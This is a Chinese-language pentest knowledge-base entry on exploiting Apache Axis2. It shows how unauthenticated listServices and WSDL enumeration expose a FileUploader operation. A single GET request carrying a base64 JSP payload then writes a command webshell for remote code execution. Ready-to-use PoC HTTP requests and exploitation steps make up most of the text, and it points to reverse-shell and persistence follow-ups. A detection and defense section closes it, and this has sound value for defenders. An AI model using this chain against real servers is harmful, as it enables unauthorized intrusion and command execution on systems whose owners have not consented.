---
id: web-java-component-axis2-list-services-fileuploader-wsdl-upload-webshell
title: Axis2 listServices 未授权枚举出业务 FileUploader 上传接口：WSDL 读出 documento(base64)/ruta/nombre 参数，单条 GET 写 JSP webshell
type: scenario
domain: web
path: web/java/component
technique: axis2-list-services-wsdl-fileuploader-arbitrary-file-write
tags:
- java
- axis2
- webservice
- wsdl
- file-upload
- arbitrary-file-write
- webshell
- unauth
- tomcat
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1294
  verified_at: '2026-12-15T06:36:21+08:00'
  notes: 已对照原文及18张图核对：listServices→FileUploader?wsdl→documento/ruta/nombre 三参数→GET 写 2.jsp→/axis2/2.jsp cmd 回显链路成立；校对时修正落点描述（原文 ruta=./ 落到 /root/2.jsp，再 mv 进 axis2 webapp 上下文根）。未实际复现。
url: /docs/web/java/component/web-java-component-axis2-list-services-fileuploader-wsdl-upload-webshell/
draft: false
kb_aliases:
- Axis2 services 未授权文件上传
- Axis2 listServices 利用
- FileUploader uploadFile webshell
- Axis2 WSDL 上传接口
- Axis2 任意文件上传 webshell
- axis2/services/listServices 利用
---

## 一句话结论

目标 Axis2 的 `/axis2/services/listServices` 未授权列出全部已部署服务，其中业务服务 `FileUploader` 的 `uploadFile` 操作在 `?wsdl` 里直接写明三个全可控入参——`documento`（xs:base64Binary，文件内容）、`ruta`（保存目录）、`nombre`（文件名）；按 Axis2 HTTP binding 的 URL 形式发一条 GET 即可把 base64 解码后的内容写到任意路径（`ruta` 任意指定；原文 `ruta=./&nombre=2.jsp` 先落到 JVM 工作目录 `/root/2.jsp`，再 `mv` 进 Axis2 webapp 上下文根），访问 `http://target/axis2/2.jsp?cmd=...` 即拿到命令执行 webshell——全程无需登录 axis2-admin。

## 原理

- **Axis2 默认暴露服务清单**：`/axis2/services/listServices` 页面不经 axis2-admin 认证就会列出所有已部署服务及其 Available Operations，每个服务项给出 Service EPR（`/axis2/services/<名>`）；再对服务请求 `?wsdl` 得到完整 WSDL：schema 里逐个参数给出名字与 XSD 类型，binding 里给出 `http:binding verb="POST"`、`http:operation location="FileUploader/uploadFile"` 等调用约定。这条「listServices → wsdl」通道让攻击者不看源码就能把业务接口的参数语义读出来。
- **WSDL 参数语义暴露文件上传**：本文服务的 `uploadFile` 入参为 `documento: xs:base64Binary`、`ruta: xs:string`、`nombre: xs:string`，分别对应 内容(base64)、目录、文件名。三个参数都由请求方任意指定，没有扩展名白名单、没有目录约束，语义上就是一个「任意路径、任意文件名写文件」的完全可控原语。
- **HTTP binding 支持 URL 直接调 operation**：WSDL 里 `FileUploaderHttpBinding` 声明了 `http:binding verb="POST"` 且 `http:operation location="FileUploader/uploadFile"`，Axis2 因此把该 operation 暴露在 `/axis2/services/FileUploader/uploadFile`；参数以 query string 传入（`?documento=...&ruta=./&nombre=2.jsp`）即可被 Axis2 解析并调用 Java 方法，无需手写 SOAP 信封。
- **落点决定升级**：`ruta` 是任意目录；`ruta=./` 相对的是目标 JVM 的工作目录（原文落在 `/root/2.jsp`，不是 webapp 目录），需要写到 Web 容器按 JSP 解析的 `axis2/` 上下文根（与 `axis2-web`、`WEB-INF` 同级）——原文截图显示把 `/root/2.jsp` `mv` 进该目录后再访问 `/axis2/2.jsp`；实战可直接在 `ruta` 填 webapp 绝对路径，或先落任意可写目录再移动。Web 容器按 JSP 解析执行，于是任意文件写一步跨到 RCE，返回 XML `<ns:return>200</ns:return>` 表示写盘成功。
- **为什么常见**：Axis2 常用于企业遗留 SOAP 服务，业务把「文件上传」做成无鉴权 WebService 操作、又没有关掉 listServices/WSDL、webapp 目录又可写，三者叠加构成利用链；本文 admin 后台默认口令已改、爆破无果，正是从这条「服务面」绕过管理后台的。

## 触发条件

- 目标部署 Apache Axis2，`/axis2/services/listServices` 或 `/axis2/services/` 无需登录即可访问，且列出业务服务（不止 Version 等内置服务）。
- 某业务服务存在「内容/目录/文件名都由入参控制」的上传类 operation（本文为 `FileUploader.uploadFile`），且经 Axis2 HTTP binding 可经 URL 调用。
- Web 容器（Tomcat 等）允许该目录解析 JSP，且 webapp 目录对运行账号可写。
- 攻击者能发起 HTTP 请求并读取响应 XML（返回码 200 或其他）。

## 利用步骤

1. 常规信息收集：目录扫描发现 `/axis2/axis2-admin/` 存在；试默认口令 `admin/axis2` 返回「Invalid auth credentials!」，爆破无果，不再纠缠后台。
2. 访问 `http://target/axis2/services/listServices`，记下全部服务名与 Available Operations；发现业务服务 `FileUploader`（EPR `/axis2/services/FileUploader`，操作仅 `uploadFile`）。
3. 访问 `http://target/axis2/services/FileUploader?wsdl`：从 schema 读出 `uploadFile` 入参 `documento: xs:base64Binary` / `ruta: xs:string` / `nombre: xs:string`；从 binding 读出 `http:binding verb="POST"` 与 `http:operation location="FileUploader/uploadFile"`——判断为任意文件上传接口。
4. 写一个最小 JSP 命令马（`Runtime.exec(request.getParameter("cmd"))` 并回显 stdout），`base64 -w0 shell.jsp` 编码。
5. 直接 GET 调用：`http://target/axis2/services/FileUploader/uploadFile?documento=<base64>&ruta=./&nombre=2.jsp`；响应 `<ns:uploadFileResponse xmlns:ns="http://ficheros/xsd"><ns:return>200</ns:return></ns:uploadFileResponse>` 即写盘成功。注意 `ruta=./` 相对 JVM 工作目录（原文落在 `/root/2.jsp`）。
6. 若文件未直接落在 webapp 目录（原文如此：在目标上 `mv /root/2.jsp ./` 移入含 `axis2-web`、`WEB-INF` 的 axis2 上下文根），先移入 Web 根；再访问 `http://target/axis2/2.jsp?cmd=id` 确认回显，得到 webshell / RCE。

## PoC

```http
GET /axis2/services/listServices HTTP/1.1
Host: target
```

```text
# GET /axis2/services/FileUploader?wsdl 关键片段（schema 与 http binding）
<xs:element name="uploadFile">
  <xs:complexType>
    <xs:sequence>
      <xs:element minOccurs="0" name="documento" nillable="true" type="xs:base64Binary"/>
      <xs:element minOccurs="0" name="ruta" nillable="true" type="xs:string"/>
      <xs:element minOccurs="0" name="nombre" nillable="true" type="xs:string"/>
    </xs:sequence>
  </xs:complexType>
</xs:element>
<wsdl:binding name="FileUploaderHttpBinding" type="axis2:FileUploaderPortType">
  <http:binding verb="POST"/>
  <wsdl:operation name="uploadFile">
    <http:operation location="FileUploader/uploadFile"/>
  </wsdl:operation>
</wsdl:binding>
```

```http
# documento = base64(JSP shell)，ruta 相对 JVM 工作目录（原文 ruta=./ 落到 /root/2.jsp，再 mv 进 axis2 webapp）
GET /axis2/services/FileUploader/uploadFile?documento=<BASE64_OF_JSP>&ruta=./&nombre=2.jsp HTTP/1.1
Host: target
```

```text
# 响应
<ns:uploadFileResponse xmlns:ns="http://ficheros/xsd"><ns:return>200</ns:return></ns:uploadFileResponse>
```

```http
# 落地后的 JSP（axis2 上下文根）
GET /axis2/2.jsp?cmd=id HTTP/1.1
Host: target
```

说明：原文用 URL 直接 GET 传参；`documento` 为 base64Binary，若目标要求走 SOAP 也可用标准 SOAP 信封等价调用。`<target>`/`<BASE64_OF_JSP>` 为占位符，不访问原文目标。

## 变体与关联

- 同页往往还可见其他业务/遗留服务的操作列表——本文截图顶部即列出 `exec`、`shell`、`writeStringToFile`、`download`、`getClassPath` 等 operation，说明目标上多半还有前人留下的后门式服务可直接尝试调用（原文未利用）；从 admin 后台利用遗留服务的变体见 [[web-java-component-axis2-admin-config-download-write-shell]]。
- 若 axis2-admin 默认口令可登录：改走上传 aar 部署命令执行服务，见 [[web-java-component-tomcat-invoker-servlet-axisadmin-aar-upload-rce]]、[[web-java-component-tomcat-axis2-17x-services-xml-mep-namespace-aar-rce]]。
- 同为「WebService 上传接口」变体：CXF 的 url 拉取式上传见 [[web-generic-file-upload-cxf-webservice-uploadfilebyurl-suffix-webshell]]；Axis2 业务 SOAP 参数注入面见 [[web-generic-sqli-axis2-soap-service-param-sqlmap]]（同一 listServices + ?wsdl 枚举流程）。
- 上传后的后续：出站仅放行 80 端口时改 80 端口反弹 shell 见 [[web-java-rce-revshell-egress-only-80-port-listener]]；Linux 留后门与持久化见 [[pentest-persistence-tinyshell-backdoor-rename-bash-rc-local]]。
- 边界：若服务列表被关闭/加鉴权、上传 operation 有扩展名或目录白名单、webapp 目录不可写或 JSP 不解析，则链不成立。

## 检测与防御

- 检测：`/axis2/services/listServices`、`/axis2/services/*?wsdl` 被外网/非运维来源访问；单条 GET 的 `/services/<服务>/<操作>` 带超长 base64 query；Axis2 webapp 目录出现新 `.jsp`（与 axis2-web、WEB-INF 同级的可疑文件）；web 容器进程派生子进程（Runtime.exec）。
- 防御：限制 `/axis2/services/` 与 `?wsdl` 的访问来源（仅内网、加认证）；业务 WebService 纳入统一鉴权；上传操作做服务端扩展名+保存目录白名单（固定目录、随机文件名、禁止相对路径/`./`）、内容魔数校验；webapp 目录对运行账号禁写；最小化部署，删除不用的服务，关闭 axis2-admin 与 listServices。
- 修复：上传接口改为鉴权后的受控接口，落盘目录移出 Web 根或禁用脚本解析（如 Tomcat 对上传目录关闭 JSP servlet 映射）。
